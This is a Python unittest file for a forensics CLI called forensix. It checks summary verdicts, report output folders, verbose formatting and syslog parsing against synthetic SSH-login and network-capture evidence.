"""Tests for the default 'forensix <evidence>' command, output isolation, verdict, and plain summary."""

import io
import json
import os
from pathlib import Path
import shutil
import sys
import tempfile
import unittest
from unittest.mock import MagicMock, patch

from forensix.case_cli import case_main
from forensix.main import main
from forensix.notes_models import InvestigatorNote, NotesDocument
from forensix.notes_storage import save_notes
from forensix.pipeline_cli import (
    format_findings_verdict,
    pipeline_main,
    print_default_summary,
    print_verbose_summary,
)
from forensix.pipeline_engine import PipelineExecutionResult


class TestDefaultCommand(unittest.TestCase):
    """Verify 'forensix <evidence>' default analysis, non-clobber outputs, and plain-language summary."""

    def setUp(self):
        self.repo_root = Path(__file__).resolve().parent.parent
        self.sample_dir = self.repo_root / "examples" / "case-synthetic"
        self.sample_cfg = self.sample_dir / "case.json"
        self.tmp_dir = tempfile.TemporaryDirectory()
        self.work_dir = Path(self.tmp_dir.name)

    def tearDown(self):
        self.tmp_dir.cleanup()

    def test_folder_with_case_json_uses_settings_and_writes_timestamped_results(self):
        out_root = self.work_dir / "forensix-results"
        stdout_buf = io.StringIO()
        orig_cwd = os.getcwd()
        try:
            os.chdir(self.work_dir)
            with patch("sys.stdout", stdout_buf):
                rc = main([str(self.sample_dir)])
        finally:
            os.chdir(orig_cwd)

        self.assertEqual(rc, 0)
        output = stdout_buf.getvalue()

        # Summary header, exact synthetic verdict, findings, sequences, reports, closing note
        self.assertIn("ForensiX Summary (CASE-2026-SYNTHETIC-001)", output)
        self.assertIn("Verdict: 6 findings need review (2 high, 2 medium, 2 low).", output)
        self.assertIn("Findings (highest severity first)", output)
        self.assertIn("Incident sequences (1)", output)
        self.assertIn("Linked by:", output)
        self.assertIn("Reports", output)
        self.assertIn("HTML report :", output)
        self.assertIn("JSON report :", output)
        self.assertIn("forensix-results/", output)
        self.assertNotIn("forensix dashboard", output)
        self.assertIn("Findings are observations to review, not conclusions about compromise.", output)

        # No 12-stage box without -v
        self.assertNotIn("Stage Execution Summary:", output)

        # Privacy and plain labels: no host machine paths and no raw enum names
        self.assertNotIn(str(self.repo_root), output)
        self.assertNotIn(str(Path.home()), output)
        for raw_enum in (
            "SAME_USER",
            "SAME_SESSION",
            "AUTHENTICATION_PRIVILEGE",
            "HOST_NETWORK",
            "SAME_PATH",
            "SAME_SOURCE",
            "TEMPORAL",
        ):
            self.assertNotIn(raw_enum, output)

        self.assertIn("var/log/auth.log:3", output)
        self.assertIn("evidence_network/traffic_incident.pcap:1", output)
        self.assertIn("login to privilege", output)
        self.assertIn("same user", output)
        self.assertIn("same file", output)
        self.assertIn("same source", output)
        self.assertIn("close in time", output)

        run_dirs = sorted(p for p in out_root.iterdir() if p.is_dir())
        self.assertEqual(len(run_dirs), 1)
        self.assertTrue((run_dirs[0] / "report_CASE-2026-SYNTHETIC-001.json").exists())
        self.assertTrue((run_dirs[0] / "report_CASE-2026-SYNTHETIC-001.html").exists())

    def test_case_json_file_direct_and_repeated_runs_create_separate_folders(self):
        out_root = self.work_dir / "forensix-results"
        orig_cwd = os.getcwd()
        try:
            os.chdir(self.work_dir)
            with patch("sys.stdout", io.StringIO()) as buf1:
                rc1 = main([str(self.sample_cfg)])
            with patch("sys.stdout", io.StringIO()) as buf2:
                rc2 = main([str(self.sample_dir)])
        finally:
            os.chdir(orig_cwd)

        self.assertEqual(rc1, 0)
        self.assertEqual(rc2, 0)
        self.assertIn("6 findings need review (2 high, 2 medium, 2 low).", buf1.getvalue())
        self.assertIn("6 findings need review (2 high, 2 medium, 2 low).", buf2.getvalue())

        run_dirs = sorted(p for p in out_root.iterdir() if p.is_dir())
        self.assertEqual(len(run_dirs), 2)
        self.assertNotEqual(run_dirs[0], run_dirs[1])
        for run_dir in run_dirs:
            self.assertTrue((run_dir / "report_CASE-2026-SYNTHETIC-001.json").exists())

    def test_output_flag_existing_output_writes_timestamped_subfolder(self):
        target_out = self.work_dir / "custom-out"
        with patch("sys.stdout", io.StringIO()):
            rc1 = main([str(self.sample_dir), "-o", str(target_out)])
        self.assertEqual(rc1, 0)
        first_json = target_out / "report_CASE-2026-SYNTHETIC-001.json"
        self.assertTrue(first_json.exists())
        first_bytes = first_json.read_bytes()

        with patch("sys.stdout", io.StringIO()):
            rc2 = main([str(self.sample_dir), "-o", str(target_out)])
        self.assertEqual(rc2, 0)
        # Original file untouched and a new timestamped subfolder created
        self.assertEqual(first_json.read_bytes(), first_bytes)
        sub_dirs = [p for p in target_out.iterdir() if p.is_dir()]
        self.assertEqual(len(sub_dirs), 1)
        self.assertTrue((sub_dirs[0] / "report_CASE-2026-SYNTHETIC-001.json").exists())

    def test_verdict_wording_all_severity_combinations(self):
        self.assertEqual(
            format_findings_verdict({"critical": 0, "high": 0, "medium": 0, "low": 0}),
            "No findings to review.",
        )
        self.assertEqual(
            format_findings_verdict({"critical": 0, "high": 0, "medium": 0, "low": 1}),
            "1 finding needs review (1 low).",
        )
        self.assertEqual(
            format_findings_verdict({"critical": 0, "high": 0, "medium": 0, "low": 2}),
            "2 findings need review (2 low).",
        )
        self.assertEqual(
            format_findings_verdict({"critical": 0, "high": 0, "medium": 2, "low": 1}),
            "3 findings need review (2 medium, 1 low).",
        )
        self.assertEqual(
            format_findings_verdict({"critical": 0, "high": 2, "medium": 2, "low": 2}),
            "6 findings need review (2 high, 2 medium, 2 low).",
        )
        self.assertEqual(
            format_findings_verdict({"critical": 1, "high": 2, "medium": 1, "low": 0}),
            "4 findings need review (1 critical, 2 high, 1 medium).",
        )

    def test_sequence_story_plain_labels_and_relative_sources_via_mock_report(self):
        mock_report = MagicMock()
        mock_report.details = {
            "detections": [
                {
                    "rule_name": "Critical Rule",
                    "matched": True,
                    "severity": "critical",
                    "start_timestamp": "2026-10-21T07:12:10+00:00",
                    "source_file": str(self.work_dir / "ev" / "var/log/auth.log"),
                    "line_number": 3,
                    "explanation": "Observed critical event.",
                }
            ],
            "incident_sequences": [
                {
                    "sequence_id": "SEQ-1",
                    "event_count": 2,
                    "highest_severity": "critical",
                    "start_timestamp": "2026-10-21T07:12:10+00:00",
                    "end_timestamp": "2026-10-21T07:15:22+00:00",
                    "relationship_types": [
                        "AUTHENTICATION_PRIVILEGE",
                        "HOST_NETWORK",
                        "SAME_SESSION",
                        "SAME_USER",
                        "SAME_PATH",
                        "SAME_SOURCE",
                        "TEMPORAL",
                    ],
                    "events": [
                        {
                            "timestamp": "2026-10-21T07:12:10+00:00",
                            "description": "Accepted ssh password",
                            "source_path": str(self.work_dir / "ev" / "var/log/auth.log"),
                            "source_line": 3,
                        },
                        {
                            "timestamp": "2026-10-21T07:15:22+00:00",
                            "description": "Privileged sudo execution",
                            "source_path": str(self.work_dir / "ev" / "var/log/auth.log"),
                            "source_line": 6,
                        },
                    ],
                }
            ],
        }
        mock_manifest = MagicMock()
        mock_manifest.case_id = "CASE-PLAIN-01"
        res = PipelineExecutionResult(
            run_manifest=mock_manifest,
            report=mock_report,
            exit_code=0,
            output_files=(
                self.work_dir / "out" / "report_CASE-PLAIN-01.html",
                self.work_dir / "out" / "report_CASE-PLAIN-01.json",
            ),
        )
        stdout_buf = io.StringIO()
        with patch("sys.stdout", stdout_buf):
            print_default_summary(res, evidence_roots=[self.work_dir / "ev"])

        output = stdout_buf.getvalue()
        self.assertIn("Verdict: 1 finding needs review (1 critical).", output)
        self.assertIn(
            "Linked by: same user, same session, login to privilege, host to network, same file, same source, close in time",
            output,
        )
        self.assertIn("var/log/auth.log:3", output)
        self.assertIn("var/log/auth.log:6", output)
        self.assertNotIn("/home/", output)

    def test_no_dashboard_prompt_or_server_invoked(self):
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(self.sample_dir), "-o", str(self.work_dir / "no-dash")])
        self.assertEqual(rc, 0)
        self.assertNotIn("forensix dashboard", buf.getvalue())

    def test_verbose_shows_stage_table(self):
        stdout_buf = io.StringIO()
        with patch("sys.stdout", stdout_buf):
            rc = main([str(self.sample_dir), "-o", str(self.work_dir / "verbose-out"), "-v"])
        self.assertEqual(rc, 0)
        out = stdout_buf.getvalue()
        self.assertIn("Stage Execution Summary:", out)
        self.assertIn("ForensiX Summary (CASE-2026-SYNTHETIC-001)", out)

    def test_existing_case_and_run_commands_unchanged(self):
        # Copy minimal synthetic host for clean test
        host_dir = self.work_dir / "host"
        (host_dir / "etc").mkdir(parents=True)
        (host_dir / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/bash\n", encoding="utf-8")

        out_case = self.work_dir / "case_out"
        buf_case = io.StringIO()
        with patch("sys.stdout", buf_case):
            rc_case = case_main(["--evidence-host-dir", str(host_dir), "-o", str(out_case)])
        self.assertEqual(rc_case, 0)
        self.assertIn("Stage Execution Summary:", buf_case.getvalue())
        self.assertNotIn("ForensiX Summary", buf_case.getvalue())

        out_run = self.work_dir / "run_out"
        buf_run = io.StringIO()
        with patch("sys.stdout", buf_run):
            rc_run = pipeline_main(["--evidence-host-dir", str(host_dir), "-o", str(out_run)])
        self.assertEqual(rc_run, 0)
        self.assertIn("Stage Execution Summary:", buf_run.getvalue())
        self.assertNotIn("ForensiX Summary", buf_run.getvalue())

        out_pipe = self.work_dir / "pipe_out"
        buf_pipe = io.StringIO()
        with patch("sys.stdout", buf_pipe):
            rc_pipe = main(["pipeline", "--evidence-host-dir", str(host_dir), "-o", str(out_pipe)])
        self.assertEqual(rc_pipe, 0)
        self.assertIn("Stage Execution Summary:", buf_pipe.getvalue())
        self.assertNotIn("ForensiX Summary", buf_pipe.getvalue())

    def test_verbose_full_sections_order_counts_line_length_and_reports_unchanged(self):
        out_v = self.work_dir / "v_out"
        out_plain = self.work_dir / "p_out"
        buf_v = io.StringIO()
        buf_p = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc_v = main([str(self.sample_dir), "-o", str(out_v), "-v"])
        with patch("sys.stdout", buf_p):
            rc_p = main([str(self.sample_dir), "-o", str(out_plain)])

        self.assertEqual(rc_v, 0)
        self.assertEqual(rc_p, 0)

        verbose_out = buf_v.getvalue()
        plain_out = buf_p.getvalue()

        # Default non-verbose output stays compact and has no verbose domain sections
        self.assertNotIn("3. Host Analysis", plain_out)
        self.assertNotIn("10. Stage Execution Summary:", plain_out)

        # Every line in -v output is strictly under 100 characters and free of '...' truncation
        self.assertNotIn("...", verbose_out)
        for idx, line in enumerate(verbose_out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")

        # Exact 11-section order (with 10. Stage Execution Summary after 1..9)
        headings = [
            "1. Verdict and Findings",
            "2. Incident Sequences",
            "3. Host Analysis",
            "4. Network Results",
            "5. Memory Results",
            "6. Timeline",
            "7. Correlation Links",
            "8. Evidence Hashes and Chain of Custody",
            "9. Investigator Notes",
            "10. Stage Execution Summary:",
            "11. Generated Reports",
        ]
        positions = [verbose_out.index(h) for h in headings]
        self.assertEqual(positions, sorted(positions))

        # No raw enum names and no machine home prefix leaked
        self.assertNotIn(str(Path.home()), verbose_out)
        self.assertNotIn(str(self.repo_root), verbose_out)
        for raw_enum in (
            "SAME_USER",
            "SAME_SESSION",
            "AUTHENTICATION_PRIVILEGE",
            "HOST_NETWORK",
            "SAME_PATH",
            "SAME_SOURCE",
            "TEMPORAL",
            "EVIDENCE_RECEIVED",
            "REPORT_GENERATED",
        ):
            self.assertNotIn(raw_enum, verbose_out)

        # Verify displayed counts match the saved JSON report from the same run
        rep_v = json.loads((out_v / "report_CASE-2026-SYNTHETIC-001.json").read_text(encoding="utf-8"))
        rep_p = json.loads((out_plain / "report_CASE-2026-SYNTHETIC-001.json").read_text(encoding="utf-8"))
        self.assertEqual(rep_v["findings_summary"], rep_p["findings_summary"])
        self.assertEqual(rep_v["details"]["severity_counts"], rep_p["details"]["severity_counts"])
        self.assertEqual(rep_v["details"]["total_correlations"], rep_p["details"]["total_correlations"])
        self.assertEqual(rep_v["details"]["total_timeline_events"], rep_p["details"]["total_timeline_events"])
        self.assertEqual(rep_v["details"]["total_incident_sequences"], rep_p["details"]["total_incident_sequences"])
        self.assertEqual(
            [(d["rule_name"], d["severity"]) for d in rep_v["details"]["detections"]],
            [(d["rule_name"], d["severity"]) for d in rep_p["details"]["detections"]],
        )

        # Check a: header includes case ID, case name, and version matching run_manifest
        header_block = "\n".join(verbose_out.splitlines()[:7])
        self.assertIn(rep_v["case_metadata"]["case_id"], header_block)
        self.assertIn(rep_v["case_metadata"]["case_name"], header_block)
        self.assertIn(f"ForensiX {rep_v['forensix_version']}", header_block)

        fs = rep_v["findings_summary"]
        det_v = rep_v["details"]
        self.assertIn("that need a look", verbose_out)
        self.assertIn("Built 1 ordered incident story from linked events.", verbose_out)
        self.assertIn(f"Read {fs['total_host_artifacts']} host artifacts", verbose_out)
        self.assertIn("No browser history found on this case.", verbose_out)
        self.assertIn(f"Read {det_v['network_packets_analyzed']} packets from the network capture.", verbose_out)
        self.assertIn("198.51.100.45:41234 -> 192.0.2.10:22 (dst port 22), flags SYN", verbose_out)
        self.assertIn(f"Found {det_v['memory_artifacts_analyzed']} memory items", verbose_out)
        self.assertIn(f"Placed {det_v['total_timeline_events']} events into time order", verbose_out)
        self.assertIn(f"Found {det_v['total_correlations']} links connecting related timeline events.", verbose_out)
        for plain_rel in ("[same file]", "[same source]", "[close in time]", "[same user]", "[login to privilege]"):
            self.assertIn(plain_rel, verbose_out)
        self.assertIn("Manifest check: not supplied", verbose_out)
        self.assertIn("No investigator notes saved for this case (0 notes).", verbose_out)
        self.assertIn("Finished 12 of 12 pipeline stages.", verbose_out)
        self.assertIn("Saved the full reports and run files to disk.", verbose_out)
        self.assertFalse((out_v / "notes_CASE-2026-SYNTHETIC-001.json").exists())

    def test_verbose_caps_and_showing_first_notices_on_large_case(self):
        mock_report = MagicMock()
        mock_report.details = {
            "detections": [
                {
                    "rule_name": f"Pattern Rule {i:02d} " + ("X" * 90),
                    "matched": True,
                    "severity": "medium",
                    "start_timestamp": "2026-10-21T10:00:00+00:00",
                    "source_file": "var/log/auth.log",
                    "line_number": i,
                    "explanation": "Long explanation " + ("word " * 30),
                }
                for i in range(1, 31)
            ],
            "incident_sequences": [
                {
                    "sequence_id": f"SEQ-{i}",
                    "event_count": 20,
                    "highest_severity": "high",
                    "start_timestamp": "2026-10-21T10:00:00+00:00",
                    "end_timestamp": "2026-10-21T10:20:00+00:00",
                    "relationship_types": ["SAME_USER", "TEMPORAL"],
                    "events": [
                        {
                            "timestamp": f"2026-10-21T10:{j:02d}:00+00:00",
                            "description": f"Step {j} " + ("detail " * 20),
                            "source_path": "var/log/auth.log",
                            "source_line": j + 1,
                        }
                        for j in range(20)
                    ],
                }
                for i in range(1, 8)
            ],
            "memory_processes": [
                {"pid": 1000 + i, "ppid": 1, "process_name": f"proc{i}", "cmdline": f"/usr/bin/proc{i} --arg=" + ("A" * 80)}
                for i in range(6)
            ],
        }
        mock_stage = MagicMock()
        mock_stage.stage_id = "host_analysis"
        mock_stage.status = "COMPLETED"
        mock_stage.duration_seconds = 0.01
        mock_stage.records_produced = 500
        mock_stage.errors = ()
        mock_stage.warnings = ()

        mock_manifest = MagicMock()
        mock_manifest.case_id = "LARGE-CASE-01"
        mock_manifest.evidence_digests = [(f"file_{i}.bin", f"{i:064x}") for i in range(7)]
        mock_manifest.stages = [mock_stage] * 12

        mock_act = MagicMock()
        mock_act.value = "EVIDENCE_RECEIVED"
        mock_cust_ev = MagicMock()
        mock_cust_ev.action_type = mock_act
        mock_cust_ev.notes = "Custody item " + ("note " * 25)
        mock_ledger = MagicMock()
        mock_ledger.validate_chain.return_value = MagicMock(is_valid=True)
        mock_ledger.events = [mock_cust_ev] * 7

        res = PipelineExecutionResult(
            run_manifest=mock_manifest,
            report=mock_report,
            custody_ledger=mock_ledger,
            exit_code=0,
            output_files=(
                self.work_dir / "report_LARGE-CASE-01.html",
                self.work_dir / "report_LARGE-CASE-01.json",
                self.work_dir / "ledger_LARGE-CASE-01.json",
                self.work_dir / "pipeline_manifest.json",
            ),
            verbose_overview={
                "host": {
                    "total": 500,
                    "by_category": {"log": 300, "authentication": 200},
                    "browser_history_count": 120,
                    "samples": [{"artifact_type": "log_event", "source_path": "var/log/syslog", "line_number": i, "raw_data": "line"} for i in range(3)],
                },
                "network": {
                    "total_packets": 200,
                    "by_protocol": {"TCP": 180, "DNS": 20, "HTTP": 0, "TLS": 0},
                    "samples": [{"timestamp": "2026-10-21T10:00:00+00:00", "event_type": "tcp_packet", "description": "TCP pkt"} for _ in range(3)],
                },
                "memory": {
                    "total": 20,
                    "process_count": 6,
                    "module_count": 7,
                    "socket_count": 7,
                    "other_samples": [{"kind": "module", "driver_path": f"/lib/mod{i}.ko", "base_address": "0x1", "size_bytes": 4096} for i in range(3)],
                },
                "timeline": {
                    "total": 15000,
                    "by_category": {"log": 14000, "network": 1000},
                    "samples": [{"timestamp": "2026-10-21T10:00:00+00:00", "category": "log", "description": f"Ev {i}"} for i in range(5)],
                },
                "correlations": {
                    "total": 50000,
                    "truncated": True,
                    "skipped": 1234,
                    "by_type": {"TEMPORAL": 49000, "SAME_USER": 1000},
                    "samples": [
                        {"relationship_type": "SAME_USER", "description": "Shared user root"},
                        {"relationship_type": "TEMPORAL", "description": "Occurred within window"},
                    ],
                },
                "manifest": None,
            },
        )

        buf = io.StringIO()
        with patch("sys.stdout", buf):
            print_verbose_summary(res)
        out = buf.getvalue()

        self.assertNotIn("...", out)
        for idx, line in enumerate(out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")

        self.assertIn("(showing first 25 of 30 - see the full report)", out)
        self.assertIn("(showing first 15 of 20 - see the full report)", out)
        self.assertIn("(showing first 5 of 7 - see the full report)", out)
        self.assertIn("(showing first 3 of 500 - see the full report)", out)
        self.assertIn("(showing first 3 of 200 - see the full report)", out)
        self.assertIn("(showing first 3 of 6 processes - see the full report)", out)
        self.assertIn("(showing first 3 of 14 modules/sockets - see the full report)", out)
        self.assertIn("(showing first 5 of 15000 - see the full report)", out)
        self.assertIn("(showing first 2 of 50000 - see the full report)", out)
        self.assertIn("Found 50,000 links (the list was capped, so some were not shown).", out)
        self.assertIn("Cap notice: links capped at 50,000; 1,234 candidates skipped.", out)

    def test_verbose_lists_existing_investigator_notes_readonly(self):
        out_dir = self.work_dir / "notes_case_out"
        note_doc = NotesDocument(
            case_id="CASE-2026-SYNTHETIC-001",
            notes=(
                InvestigatorNote(
                    author="Examiner A",
                    target="case",
                    text="Confirmed ssh login matches scheduled test.",
                ),
            ),
        )
        notes_path = save_notes(note_doc, out_dir)
        pre_bytes = notes_path.read_bytes()
        pre_mtime = notes_path.stat().st_mtime_ns

        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(self.sample_dir), "-o", str(out_dir), "-v"])
        self.assertEqual(rc, 0)

        out = buf.getvalue()
        self.assertIn("Found 1 saved investigator note for this case.", out)
        self.assertIn("Confirmed ssh login matches scheduled test.", out)
        self.assertEqual(notes_path.read_bytes(), pre_bytes)
        self.assertEqual(notes_path.stat().st_mtime_ns, pre_mtime)

    def test_verbose_network_protocol_sum_and_temporal_window_wording(self):
        from forensix.case_config import load_case_config_from_file
        from forensix.pipeline_engine import run_pipeline

        cfg = load_case_config_from_file(self.sample_cfg)
        out_dir = self.work_dir / "audit_out"
        object.__setattr__(cfg, "output_dir", out_dir)
        res = run_pipeline(cfg)

        ov = res.verbose_overview
        net_ov = ov["network"]
        proto_counts = net_ov["by_protocol"]
        self.assertEqual(sum(proto_counts.values()), net_ov["total_packets"])

        corr_ov = ov["correlations"]
        self.assertEqual(sum(corr_ov["by_type"].values()), corr_ov["total"])

        buf = io.StringIO()
        with patch("sys.stdout", buf):
            print_verbose_summary(res, evidence_roots=[cfg.evidence_host_dir, self.sample_dir])
        out = buf.getvalue()

        # Check g: exact protocol sum equals total_packets
        self.assertIn(
            f"Protocols: TCP: {proto_counts['TCP']}, DNS: {proto_counts['DNS']}, "
            f"HTTP: {proto_counts['HTTP']}, TLS: {proto_counts['TLS']}, UDP: {proto_counts['UDP']}",
            out,
        )
        # Check j: clean time-window wording without 'configured window:'
        self.assertNotIn("configured window:", out)
        self.assertIn("inside the 300s window.", out)

    def test_help_omits_removed_dashboard_commands(self):
        stdout_buf = io.StringIO()
        with patch("sys.stdout", stdout_buf):
            with self.assertRaises(SystemExit) as cm:
                main(["--help"])
        self.assertEqual(cm.exception.code, 0)
        help_out = stdout_buf.getvalue()
        self.assertIn("usage: forensix <evidence-folder-or-case.json> [options]", help_out)
        self.assertIn("-v, --verbose", help_out)
        self.assertIn("--version", help_out)
        self.assertNotIn("forensix dashboard", help_out)
        self.assertNotIn("127.0.0.1:8080", help_out)
        self.assertNotIn("Viewing results in a browser", help_out)

    def test_help_shows_other_commands_section(self):
        stdout_buf = io.StringIO()
        with patch("sys.stdout", stdout_buf):
            with self.assertRaises(SystemExit) as cm:
                main(["--help"])
        self.assertEqual(cm.exception.code, 0)
        help_out = stdout_buf.getvalue()
        self.assertIn("Other commands, and when to use them", help_out)
        self.assertIn("forensix pipeline   Run the V9 pipeline with its own options.", help_out)

    def test_default_command_never_opens_webbrowser(self):
        with patch("webbrowser.open") as mock_open, patch("sys.stdout", io.StringIO()):
            rc = main([str(self.sample_dir), "-o", str(self.work_dir / "no-browser")])
        self.assertEqual(rc, 0)
        mock_open.assert_not_called()

    def test_folder_without_case_json_discovers_pcaps_top_level_and_nested(self):
        src_pcap = self.sample_dir / "evidence_network" / "traffic_incident.pcap"
        ev_dir = self.work_dir / "plain_folder_pcaps"
        (ev_dir / "evidence_network").mkdir(parents=True)
        shutil.copy2(src_pcap, ev_dir / "top_capture.pcap")
        shutil.copy2(src_pcap, ev_dir / "evidence_network" / "nested_capture.pcap")

        out_dir = self.work_dir / "plain_pcaps_out"
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            rc = main([str(ev_dir), "-o", str(out_dir), "-v"])
        self.assertEqual(rc, 0)

        out = buf.getvalue()
        self.assertNotIn("...", out)
        for idx, line in enumerate(out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")

        reports = list(out_dir.glob("report_*.json"))
        self.assertEqual(len(reports), 1)
        rep = json.loads(reports[0].read_text(encoding="utf-8"))
        pkt_count = int(rep["details"]["network_packets_analyzed"])
        self.assertGreater(pkt_count, 0)
        self.assertIn(f"Read {pkt_count} packets from the network capture.", out)
        self.assertIn(f"Total packets: {pkt_count}", out)
        self.assertIn("Protocols: TCP:", out)
        self.assertIn("Network analysis   completed", out)

    def test_folder_without_case_json_reports_unreadable_pcap_in_default_and_verbose(self):
        ev_dir = self.work_dir / "bad_pcap_folder"
        ev_dir.mkdir(parents=True)
        # PCAP-NG magic header is rejected by classic PcapParser
        (ev_dir / "capture.pcap").write_bytes(b"\x0a\x0d\x0d\x0a" + b"\x00" * 24)

        out_def = self.work_dir / "bad_pcap_def"
        buf_def = io.StringIO()
        with patch("sys.stdout", buf_def):
            rc_def = main([str(ev_dir), "-o", str(out_def)])
        self.assertEqual(rc_def, 2)
        def_out = buf_def.getvalue()
        self.assertIn("Network capture notice", def_out)
        self.assertIn("Could not read capture: Error analyzing 'capture.pcap':", def_out)

        out_v = self.work_dir / "bad_pcap_v"
        buf_v = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc_v = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc_v, 2)
        v_out = buf_v.getvalue()
        self.assertNotIn("...", v_out)
        for idx, line in enumerate(v_out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")
        self.assertIn("Found network capture file(s), but could not read packets from them.", v_out)
        self.assertIn("Total packets: 0", v_out)
        self.assertIn("Capture could not be read: Error analyzing 'capture.pcap':", v_out)

    def test_folder_without_case_json_respects_allow_symlinks_and_domains_for_pcaps(self):
        src_pcap = self.sample_dir / "evidence_network" / "traffic_incident.pcap"
        outside_pcap = self.work_dir / "outside.pcap"
        shutil.copy2(src_pcap, outside_pcap)

        ev_dir = self.work_dir / "symlink_folder"
        (ev_dir / "etc").mkdir(parents=True)
        (ev_dir / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/bash\n", encoding="utf-8")
        (ev_dir / "linked.pcap").symlink_to(outside_pcap)

        # Default (allow_symlinks=False) skips symlinked PCAP
        out_no_sym = self.work_dir / "no_sym_out"
        buf_no_sym = io.StringIO()
        with patch("sys.stdout", buf_no_sym):
            rc_no_sym = main([str(ev_dir), "-o", str(out_no_sym), "-v"])
        self.assertEqual(rc_no_sym, 0)
        self.assertIn("Total packets: 0", buf_no_sym.getvalue())

        # With --allow-symlinks, symlinked PCAP is analyzed
        out_sym = self.work_dir / "sym_out"
        buf_sym = io.StringIO()
        with patch("sys.stdout", buf_sym):
            rc_sym = main([str(ev_dir), "-o", str(out_sym), "--allow-symlinks", "-v"])
        self.assertEqual(rc_sym, 0)
        self.assertNotIn("Total packets: 0", buf_sym.getvalue())
        self.assertIn("Network analysis   completed", buf_sym.getvalue())

        # With --domains host, PCAP is not analyzed
        out_host_only = self.work_dir / "host_only_out"
        buf_host_only = io.StringIO()
        with patch("sys.stdout", buf_host_only):
            rc_host_only = main([str(ev_dir), "-o", str(out_host_only), "--allow-symlinks", "--domains", "host", "-v"])
        self.assertEqual(rc_host_only, 0)
        self.assertIn("Total packets: 0", buf_host_only.getvalue())
        self.assertIn("Network analysis   skipped", buf_host_only.getvalue())

    def test_verbose_correlation_summary_truncated_wording(self):
        mock_report = MagicMock()
        mock_report.details = {"detections": [], "incident_sequences": []}
        mock_manifest = MagicMock()
        mock_manifest.case_id = "CASE-CORR-TRUNC"
        mock_manifest.evidence_digests = ()
        mock_manifest.stages = ()
        res = PipelineExecutionResult(
            run_manifest=mock_manifest,
            report=mock_report,
            exit_code=0,
            output_files=(),
            verbose_overview={
                "correlations": {
                    "total": 50000,
                    "truncated": True,
                    "skipped": 9876,
                    "by_type": {"TEMPORAL": 50000},
                    "samples": [{"relationship_type": "TEMPORAL", "description": "Occurred within window"}],
                },
            },
        )
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            print_verbose_summary(res)
        out = buf.getvalue()
        for idx, line in enumerate(out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")
        self.assertIn("Found 50,000 links (the list was capped, so some were not shown).", out)
        self.assertIn("the list was capped, so some were not shown", out)
        self.assertIn("Cap notice: links capped at 50,000; 9,876 candidates skipped.", out)

    def test_verbose_correlation_summary_untruncated_wording(self):
        mock_report = MagicMock()
        mock_report.details = {"detections": [], "incident_sequences": []}
        mock_manifest = MagicMock()
        mock_manifest.case_id = "CASE-CORR-FULL"
        mock_manifest.evidence_digests = ()
        mock_manifest.stages = ()
        res = PipelineExecutionResult(
            run_manifest=mock_manifest,
            report=mock_report,
            exit_code=0,
            output_files=(),
            verbose_overview={
                "correlations": {
                    "total": 42,
                    "truncated": False,
                    "skipped": 0,
                    "by_type": {"SAME_USER": 42},
                    "samples": [{"relationship_type": "SAME_USER", "description": "Shared user root"}],
                },
            },
        )
        buf = io.StringIO()
        with patch("sys.stdout", buf):
            print_verbose_summary(res)
        out = buf.getvalue()
        self.assertIn("Found 42 links connecting related timeline events.", out)
        self.assertNotIn("the list was capped", out)
        self.assertNotIn("Cap notice:", out)

    def test_folder_bsd_syslog_infers_year_triggers_detections_and_warns_user(self):
        from datetime import datetime, timezone
        ev_dir = self.work_dir / "bsd_infer_ev"
        auth_file = ev_dir / "var" / "log" / "auth.log"
        auth_file.parent.mkdir(parents=True)
        auth_file.write_text(
            "Oct 21 03:14:15 host sshd[123]: Failed password for invalid user admin from 198.51.100.45 port 41234 ssh2\n"
            "Oct 21 03:14:18 host sshd[123]: Failed password for invalid user admin from 198.51.100.45 port 41235 ssh2\n"
            "Oct 21 03:14:22 host sshd[123]: Failed password for user_1002 from 198.51.100.45 port 41236 ssh2\n"
            "Oct 21 03:14:25 host sshd[123]: Accepted password for user_1002 from 198.51.100.45 port 41237 ssh2\n"
            "Oct 21 03:15:00 host sudo: user_1002 : TTY=pts/0 ; PWD=/home/user_1002 ; USER=root ; COMMAND=/bin/bash\n",
            encoding="utf-8",
        )
        mtime_epoch = datetime(2025, 10, 21, 4, 0, 0, tzinfo=timezone.utc).timestamp()
        os.utime(auth_file, (mtime_epoch, mtime_epoch))

        out_def = self.work_dir / "bsd_infer_def"
        buf_def = io.StringIO()
        with patch("sys.stdout", buf_def):
            rc_def = main([str(ev_dir), "-o", str(out_def)])
        self.assertEqual(rc_def, 0)
        def_out = buf_def.getvalue()
        self.assertIn("2 findings need review (1 high, 1 medium).", def_out)
        self.assertIn("Host log notice", def_out)
        self.assertIn("Inferred year 2025 for yearless BSD syslog timestamps", def_out)
        self.assertIn("--log-year 2025", def_out)

        out_v = self.work_dir / "bsd_infer_v"
        buf_v = io.StringIO()
        with patch("sys.stdout", buf_v):
            rc_v = main([str(ev_dir), "-o", str(out_v), "-v"])
        self.assertEqual(rc_v, 0)
        v_out = buf_v.getvalue()
        self.assertIn("Found 2 things that need a look (1 high, 1 medium).", v_out)
        self.assertIn("Repeated Failed SSH Attempts Followed by Successful SSH Login", v_out)
        self.assertIn("SSH Authentication Followed by Sudo", v_out)
        self.assertIn("Inferred year 2025 for yearless BSD syslog timestamps", v_out)
        for idx, line in enumerate(v_out.splitlines(), start=1):
            self.assertLess(len(line), 100, f"Line {idx} exceeds 99 chars ({len(line)}): {line}")

        rep = json.loads((out_v / "report_case.json").read_text(encoding="utf-8"))
        self.assertTrue(
            any("Inferred year 2025" in w for w in rep["limitations"]["warnings"]),
            rep["limitations"]["warnings"],
        )

        # Explicit --log-year suppresses inference warning
